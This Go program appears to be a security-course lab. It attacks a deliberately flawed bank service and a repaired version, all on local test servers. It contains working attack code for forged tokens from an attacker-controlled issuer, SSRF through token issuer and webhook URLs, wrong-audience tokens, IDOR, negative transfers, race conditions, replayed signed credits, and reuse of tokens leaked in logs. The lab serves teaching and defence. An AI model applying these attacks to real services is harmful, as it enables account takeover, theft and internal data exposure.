// Command reviewlab attacks the program from the checkpoint of Module 19, and its repaired
// version.
//
//	go run ./19-security/reviewlab    # 1 s. Spoiler: do the checkpoint first.
package main

import (
	"bytes"
	"context"
	"crypto/ed25519"
	"encoding/base64"
	"encoding/json"
	"fmt"
	"io"
	"log/slog"
	"net/http"
	"net/http/httptest"
	"strings"
	"sync"
	"sync/atomic"
	"time"
)

// A world has one bank, the login service, an attacker's server and something inside.
type world struct {
	h        http.Handler
	log      bytes.Buffer
	sum      func(account string) int64
	login    *httptest.Server
	key      ed25519.PrivateKey
	broken   atomic.Bool // the login service has a bad moment
	attacker *httptest.Server
	inside   *httptest.Server
	asked    atomic.Bool // the inside was asked
	partner  []byte
	mail     string // a credit that the partner has really sent
}

func (w *world) close() { w.login.Close(); w.attacker.Close(); w.inside.Close() }

func token(key ed25519.PrivateKey, m map[string]any) string {
	b, _ := json.Marshal(m)
	s := base64.RawURLEncoding.EncodeToString([]byte(`{"alg":"EdDSA"}`)) + "." + base64.RawURLEncoding.EncodeToString(b)
	return s + "." + base64.RawURLEncoding.EncodeToString(ed25519.Sign(key, []byte(s)))
}

func (w *world) token(who, audience string) string {
	return token(w.key, map[string]any{"iss": w.login.URL, "sub": who, "aud": audience, "exp": time.Now().Add(time.Minute).Unix()})
}

const inside = "inside: password=hunter2"

func newWorld(fixed bool) *world {
	w := &world{partner: []byte("shared with the partner")}
	pub, key, _ := ed25519.GenerateKey(nil)
	w.key = key
	w.login = httptest.NewServer(http.HandlerFunc(func(rw http.ResponseWriter, _ *http.Request) {
		if w.broken.Load() {
			http.Error(rw, "try again", http.StatusServiceUnavailable)
			return
		}
		rw.Write(pub)
	}))
	w.inside = httptest.NewServer(http.HandlerFunc(func(rw http.ResponseWriter, _ *http.Request) {
		w.asked.Store(true)
		io.WriteString(rw, inside)
	}))
	w.mail = `{"id":"c-1","to":"A1","cents":500}`
	balance := map[string]int64{"A1": 1000, "B1": 1000, "M1": 100}
	owner := map[string]string{"A1": "ann", "B1": "bob", "M1": "mia"}
	reports := map[string]string{"1001": "ann's year", "1002": "bob's year"}
	log := slog.New(slog.NewTextHandler(&w.log, nil))
	audit := func(string, transfer) { time.Sleep(20 * time.Millisecond) }
	if !fixed {
		b := &Bank{balance: balance, owner: owner, reports: reports, today: map[string]int64{}, limit: 1000, partner: w.partner, log: log, client: http.DefaultClient, audit: audit}
		w.h, w.sum = b.Handler(), func(a string) int64 { b.mu.Lock(); defer b.mu.Unlock(); return b.balance[a] }
		return w
	}
	b := &Fixed{balance: balance, owner: owner, reports: reports, of: map[string]string{"1001": "ann", "1002": "bob"}, today: map[string]int64{},
		done: map[string]bool{}, limit: 1000, partner: w.partner, issuer: w.login.URL, log: log, client: outside(), audit: audit}
	b.key = func(ctx context.Context) (ed25519.PublicKey, error) {
		req, _ := http.NewRequestWithContext(ctx, "GET", b.issuer+"/key", nil)
		res, err := http.DefaultClient.Do(req)
		if err != nil {
			return nil, err
		}
		defer res.Body.Close()
		k, err := io.ReadAll(io.LimitReader(res.Body, 100))
		if err != nil || res.StatusCode != 200 || len(k) != ed25519.PublicKeySize {
			return nil, fmt.Errorf("no key: %s", res.Status)
		}
		return k, nil
	}
	w.h, w.sum = b.Handler(), func(a string) int64 { b.mu.Lock(); defer b.mu.Unlock(); return b.balance[a] }
	return w
}

func (w *world) do(method, path, token, body string, header ...string) string {
	r := httptest.NewRequest(method, path, strings.NewReader(body))
	r.Header.Set("Authorization", "Bearer "+token)
	for i := 0; i+1 < len(header); i += 2 {
		r.Header.Set(header[i], header[i+1])
	}
	a := httptest.NewRecorder()
	w.h.ServeHTTP(a, r)
	return fmt.Sprint(a.Code, " ", a.Body.String())
}

// attacks return true if they work. Mia is the attacker, and also an ordinary customer.
var attacks = []struct {
	name string
	f    func(w *world) bool
}{
	{"a token from her own login service", func(w *world) bool {
		pub, key, _ := ed25519.GenerateKey(nil)
		w.attacker = httptest.NewServer(http.HandlerFunc(func(rw http.ResponseWriter, _ *http.Request) { rw.Write(pub) }))
		t := token(key, map[string]any{"iss": w.attacker.URL, "sub": "ann", "aud": "bank", "exp": time.Now().Add(time.Hour).Unix()})
		return strings.Contains(w.do("GET", "/balance?account=A1", t, ""), "A1 1000")
	}},
	{"without a login: iss points to the inside", func(w *world) bool {
		w.do("GET", "/balance?account=A1", token(w.key, map[string]any{"iss": w.inside.URL}), "")
		return w.asked.Load()
	}},
	{"ann's token for the newsletter service", func(w *world) bool {
		return strings.Contains(w.do("GET", "/balance?account=A1", w.token("ann", "newsletter"), ""), "A1 1000")
	}},
	{"her own account first, then ann's", func(w *world) bool {
		return strings.Contains(w.do("GET", "/balance?account=M1&account=A1", w.token("mia", "bank"), ""), "A1 1000")
	}},
	{"the report with the number 1001", func(w *world) bool {
		return strings.Contains(w.do("GET", "/reports/1001", w.token("mia", "bank"), ""), "ann's year")
	}},
	{"a transfer of -900 to ann", func(w *world) bool {
		w.do("POST", "/transfers", w.token("mia", "bank"), `{"from":"M1","to":"A1","cents":-900}`)
		return w.sum("M1") > 100
	}},
	{"the same 100 ten times at once", func(w *world) bool {
		var wg sync.WaitGroup
		for range 10 {
			wg.Go(func() {
				w.do("POST", "/transfers", w.token("mia", "bank"), `{"from":"M1","to":"B1","cents":100}`)
			})
		}
		wg.Wait()
		return w.sum("M1") < 0
	}},
	{"a webhook that points to the inside", func(w *world) bool {
		return strings.Contains(w.do("POST", "/transfers", w.token("mia", "bank"), `{"from":"M1","to":"B1","cents":1,"webhook":"`+w.inside.URL+`"}`), "hunter2")
	}},
	{"the partner's credit a second time", func(w *world) bool {
		sig := sign(w.partner, w.mail)
		w.do("POST", "/partner/credits", "", w.mail, "Signature", sig)
		w.do("POST", "/partner/credits", "", w.mail, "Signature", sig)
		return w.sum("A1") > 1500
	}},
	{"reads the log after the login service had a bad moment", func(w *world) bool {
		w.broken.Store(true)
		w.do("GET", "/balance?account=A1", w.token("ann", "bank"), "")
		w.broken.Store(false)
		_, after, ok := strings.Cut(w.log.String(), "eyJ")
		if !ok {
			return false
		}
		stolen := "eyJ" + strings.TrimRight(strings.Fields(after)[0], `"\`)
		return strings.Contains(w.do("GET", "/balance?account=A1", stolen, ""), "A1 1000")
	}},
}

func attack(i int, fixed bool) bool {
	w := newWorld(fixed)
	w.attacker = httptest.NewServer(http.NotFoundHandler())
	first := w.attacker
	defer func() { first.Close(); w.close() }()
	return attacks[i].f(w)
}

func main() {
	fmt.Printf("%-58s%12s%12s\n", "", "checkpoint", "repaired")
	for i, a := range attacks {
		s := func(ok bool) string {
			if ok {
				return "WORKS"
			}
			return "·"
		}
		fmt.Printf("%-58s%12s%12s\n", a.name, s(attack(i, false)), s(attack(i, true)))
	}
}
